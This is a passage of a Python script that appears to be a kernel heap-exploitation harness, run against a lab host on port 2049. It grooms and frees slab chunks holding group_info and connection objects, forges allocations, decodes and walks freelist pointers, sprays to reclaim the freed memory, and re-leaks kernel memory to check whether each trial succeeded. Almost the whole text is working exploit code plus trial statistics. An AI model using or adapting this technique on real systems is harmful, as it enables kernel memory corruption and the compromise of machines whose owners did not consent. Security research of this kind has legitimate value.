                            socks=len(rig.burst_conns(rig.a.burst)))
    # ---- adaptive spray, re-leak after every OPEN
    sp = rig.spray()
    out["spray"] = sp
    out["delay"] = sp["delay"]
    out["opens"] = sp["opens"]
    out["fallback"] = sp["fallback"]
    out["sent"] = sp["sent"]
    blob = rig.releak()
    out = finish(rig, out, blob)
    # parked misses are closed only now (after the reclaim)
    h = rig.ctx.get("hunt") or {}
    if park and h.get("misses"):
        out["miss_cleanup"] = rig.close_misses(h["misses"])
        h["misses"] = []
    rig.disarm()
    out["ok"] = bool(out["all_three"] and out["structural_all"]
                     and out.get("healthy") is True)
    out["secs"] = round(time.time() - t0, 2)
    return out


def trial_v3(rig, park=True, settle=None):
    t0 = time.time()
    rig.trial = len(FREE_LOG)
    out = dict(variant="v3", park=park, settle=settle)
    pre = prepare(rig, park=park, settle=settle)
    out.update(pre)
    if not pre.get("ok"):
        rig.disarm()
        out["secs"] = round(time.time() - t0, 2)
        return out
    lab = rig.lab
    A, S, T = (rig.ctx["chunks"][k]["addr"] for k in ("A", "S", "T"))
    targets = (A, S, T)
    # ---- A-forge vehicle created BEFORE S/T are freed: its conn allocation
    #      cannot steal S or T.
    try:
        v = rig.new_vehicle(rig.a.vslots, targets)
    except SetupFail as exc:
        rig.disarm()
        out["err"] = "vehicle: %s" % exc
        out["secs"] = round(time.time() - t0, 2)
        return out
    out["vehicle"] = dict(nslots=v["nslots"], mr=v["mr"], conns=v["conns"],
                          stolen=v["stolen"], primed=v["primed"])
    plan, why = rig.forge(v, [("A", A)], taglen=64)
    if plan is None:
        rig.disarm()
        out["err"] = "forge A: %s" % why
        out["secs"] = round(time.time() - t0, 2)
        return out
    out["forge"] = [dict(kind=p["kind"], src=p["src"], dst=p["dst"],
                         addr="%#x" % p["addr"], target="%#x" % p["target"],
                         st=p["st"], ok=p["ok"]) for p in plan]
    out["forge_conn_not_target"] = not (set(
        int(c, 16) for c in v["conns"]) & set(targets))
    out["pre"] = out.get("pre") or {}
    # ---- free T, then S through their OWN owner slots
    out["owner_free"] = {}
    for kind in ("T", "S"):
        rec = rig.owner_free(kind, "reclaim")
        blob = rig.releak()
        vd = rig.classify(blob, kind) if blob is not None else "no-blob"
        rec["verdict"] = vd
        if vd in ("untouched", "ours_live") and "err" not in rec:
            # repair: the store did not free it; the slot still points at the
            # same gi, so a second store frees the request cred (harmless) or
            # the gi (if the first store never ran).  Never a double free.
            rep = rig.owner_free(kind, "repair")
            blob2 = rig.releak()
            rep["verdict"] = rig.classify(blob2, kind) if blob2 is not None \
                else "no-blob"
            rec["repair"] = rep
        out["owner_free"][kind] = rec
    if rig.a.burst:
        out["burst"] = dict(k=rig.a.burst, where="after S owner free",
                            socks=len(rig.burst_conns(rig.a.burst)))
    # ---- free A with one op: DESTROY the A-forge vehicle
    pre_free = dict((k, lab.kc.read(a, CHUNK)) for k, a in
                    (("A", A), ("S", S), ("T", T)))
    st = lab.ch.destroy(v["s"].sid)
    out["destroy"] = st
    time.sleep(0.02)
    FREE_LOG.append(dict(trial=rig.trial, addr="%#x" % A, kind="A",
                         method="destroy-forge",
                         usage=(1 if any(p["kind"] == "A" for p in plan) else 0)))
    out["freed_diff"] = {}
    out["freed_vs_snap"] = {}
    for k, a in (("A", A), ("S", S), ("T", T)):
        cur = lab.kc.read(a, CHUNK)
        d = [i for i in range(CHUNK) if cur[i] != pre_free[k][i]]
        out["freed_diff"][k] = dict(changed=len(d), offs=d[:12],
                                    fp=cur[0x20:0x28].hex())
        snap = rig.ctx["snap"][k]
        ds = [i for i in range(CHUNK) if cur[i] != snap[i]]
        out["freed_vs_snap"][k] = dict(changed=len(ds), offs=ds[:12],
                                       free_sig=(
                                           bool(ds) and cur[0x20:0x28] != snap[0x20:0x28]
                                           and all(i < 4 or 0x20 <= i < 0x28
                                                   for i in ds)))
    try:
        rnd = RK.decode_free(lab, A, S)
        walk = Z.fl_walk(lab, A, rnd, 8)
        out["chain"] = dict(tail=["%#x" % x for x in walk],
                            A_to_S=(len(walk) > 1 and walk[1] == S),
                            S_to_T=(len(walk) > 2 and walk[2] == T),
                            no_dup=(len(walk) == len(set(walk))))
    except (ValueError, IndexError):
        out["chain"] = dict(err=True)
    sp = rig.spray()
    out["spray"] = sp
    out["delay"] = sp["delay"]
    out["opens"] = sp["opens"]
    out["fallback"] = sp["fallback"]
    out["sent"] = sp["sent"]
    blob = rig.releak()
    out = finish(rig, out, blob)
    h = rig.ctx.get("hunt") or {}
    if park and h.get("misses"):
        out["miss_cleanup"] = rig.close_misses(h["misses"])
        h["misses"] = []
    rig.disarm()
    out["ok"] = bool(out["all_three"] and out["structural_all"]
                     and out.get("healthy") is True)
    out["secs"] = round(time.time() - t0, 2)
    return out


# ==================================================================== driver
def free_audit(trials):
    """Every kfree operand was a live object: owner-slot frees must show
    group_info usage 1 -> 0, the prep free of A likewise, and the destroy
    paths free a live conn (A) or a live 14-gid group_info (S/T)."""
    bad = []
    for t in trials:
        for k, v in (t.get("owner_free") or {}).items():
            if v.get("usage_before") != 1 or v.get("usage_after") != 0:
                bad.append([t.get("i"), k, "owner", v.get("usage_before"),
                            v.get("usage_after")])
        fa = t.get("free_A_prep") or {}
        if fa and (fa.get("usage_before") != 1
                   or fa.get("usage_after") != 0):
            bad.append([t.get("i"), "A", "prep", fa.get("usage_before"),
                        fa.get("usage_after")])
        if t.get("pre", {}).get("A_conn_shaped") is not True:
            bad.append([t.get("i"), "A", "conn_not_shaped"])
    return dict(violations=bad, ok=not bad)


def summarize(trials, variant, park):
    n = len(trials)
    ok = sum(1 for t in trials if t.get("ok"))
    all3 = sum(1 for t in trials if t.get("all_three"))
    pos = dict((k, sum(1 for t in trials
                       if k in (t.get("landed") or []))) for k in "AST")
    setups = collections.Counter(t.get("stage") or "ok" for t in trials)
    delays = collections.defaultdict(list)
    for t in trials:
        for k, v in (t.get("delay") or {}).items():
            if isinstance(v, int):
                delays[k].append(v)
    return dict(variant=variant, park=park, n=n, ok=ok, all_three=all3,
                rate_all_three=pct(all3, n), rate_ok=pct(ok, n),
                positions=pos, setup_stages=dict(setups),
                delay=dict((k, dict(n=len(v),
                                    mean=round(sum(v) / len(v), 2),
                                    min=min(v), max=max(v), vals=sorted(v)))
                           for k, v in delays.items()),
                fallbacks=sum(1 for t in trials if t.get("fallback")),
                chain_ok=sum(1 for t in trials
                             if (t.get("chain") or {}).get("A_to_S")
                             and (t.get("chain") or {}).get("S_to_T")),
                healthy=sum(1 for t in trials
                            if t.get("healthy") is True),
                structural=sum(1 for t in trials
                               if t.get("structural_all") is True),
                leak_vs_kcore=sum(1 for t in trials
                                  if t.get("final_leak_vs_kcore")
                                  and all(t["final_leak_vs_kcore"].values())),
                conn_not_target=sum(1 for t in trials
                                    if t.get("forge_conn_not_target") is True),
                free_audit=free_audit(trials))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("mode", nargs="?", default="run",
                    choices=("probe", "run", "settle"))
    ap.add_argument("--variant", default="v1", choices=("v1", "v3"))
    ap.add_argument("--park", type=int, default=1)
    ap.add_argument("--settle", type=float, default=None)
    ap.add_argument("--n", type=int, default=15)
    ap.add_argument("--attempts", type=int, default=3)
    ap.add_argument("--host", default="10.0.3.50")
    ap.add_argument("--port", type=int, default=2049)
    ap.add_argument("--prespray", type=int, default=10)
    ap.add_argument("--vslots", type=int, default=42)
    ap.add_argument("--maxsocks", type=int, default=140)
    ap.add_argument("--maxopen", type=int, default=64)
    ap.add_argument("--hardcap", type=int, default=256)
    ap.add_argument("--burst", type=int, default=0)
    ap.add_argument("--maxtry", type=int, default=10)
    ap.add_argument("--verbose", type=int, default=0)
    ap.add_argument("--json", default="experiments/zo2_reclaim.json")
    a = ap.parse_args()
    try:
        resource.setrlimit(resource.RLIMIT_NOFILE, (65535, 65535))
    except (ValueError, OSError):
        pass
    lab = RK.Lab(a)
    rig = Rig(lab, a)
    L("[P1] gi sessions=%d bases=%d watch pool=%d"
      % (len(rig.gi_sessions), len(lab.ch.gid_bases), len(rig.watches)))
    out = dict(mode=a.mode, variant=a.variant, park=bool(a.park),
               settle=a.settle, trials=[], free_log=FREE_LOG, args=vars(a))
    sett = a.settle if not a.park else None
    fn = trial_v1 if a.variant == "v1" else trial_v3
    # standalone settle measurement
    if a.mode == "settle":
        outs = []
        for i in range(a.n):
            try:
                r = trial_v1(rig, park=False, settle=(a.settle or 1.0))
            except SetupFail as exc:
                r = dict(err="SETUP %s" % exc, stage="setup")
            r["i"] = i
            outs.append(r)
            L("[settle %02d] %s" % (i, json.dumps(
                dict(hunt=(r.get("hunt") or {}).get("k"),
                     settle=(r.get("miss_cleanup") or {}).get("settle"),
                     delay=(r.get("delay") or {}).get("A"),
                     landed=r.get("landed"), err=r.get("err")), default=Z._js)))
        out["trials"] = outs
        out["summary"] = summarize(outs, "settle", False)
        with open(a.json, "w") as fh:
            json.dump(out, fh, indent=1, default=Z._js)
        return 0
    for i in range(a.n):
        r = None
        last = None
        for att in range(a.attempts):
            try:
                r = fn(rig, park=bool(a.park), settle=sett)
            except SetupFail as exc:
                r = dict(err="SETUP %s" % exc, stage="setup")
            except (OSError, RuntimeError, ValueError) as exc:
                r = dict(err="EXC %r" % exc, stage="exc")
            r["attempt"] = att
            last = r
            if r.get("stage") in (None, "ok") and not (
                    r.get("err", "") or "").startswith("no triple"):
                break
            # a missing watch/triple/hunt is a setup retry, not a trial
            if r.get("stage") in ("triple", "mapping", "watch", "hunt",
                                  "freeA", "snapshot") and att + 1 < a.attempts:
                L("[run %02d] setup retry %d: %s" % (i, att, r.get("err")))
                rig.disarm()
                continue
            break
        r = last or dict(err="no result")
        r["i"] = i
        out["trials"].append(r)
        if a.mode == "probe":
            L(json.dumps(r, indent=1, default=Z._js))
        L("[%s %02d] park=%s tri=%s hunt=%s delay=%s opens=%s fb=%s landed=%s "
          "struct=%s chain=%s healthy=%s err=%s %.1fs"
          % (a.variant, i, a.park, (r.get("triple") or {}).get("A"),
             (r.get("hunt") or {}).get("k"), r.get("delay"),
             r.get("opens"), r.get("fallback"), r.get("landed"),
             r.get("structural_all"), (r.get("chain") or {}).get("A_to_S"),
             r.get("healthy"), r.get("err"), r.get("secs", 0)))
        with open(a.json, "w") as fh:
            json.dump(out, fh, indent=1, default=Z._js)
    out["summary"] = summarize(out["trials"], a.variant, bool(a.park))
    L("[%s] all-three %d/%d %s ; ok %d/%s"
      % (a.variant, out["summary"]["all_three"], a.n,
         out["summary"]["rate_all_three"], out["summary"]["ok"],
         out["summary"]["rate_ok"]))
    with open(a.json, "w") as fh:
        json.dump(out, fh, indent=1, default=Z._js)
    return 0


if __name__ == "__main__":
    sys.exit(main())
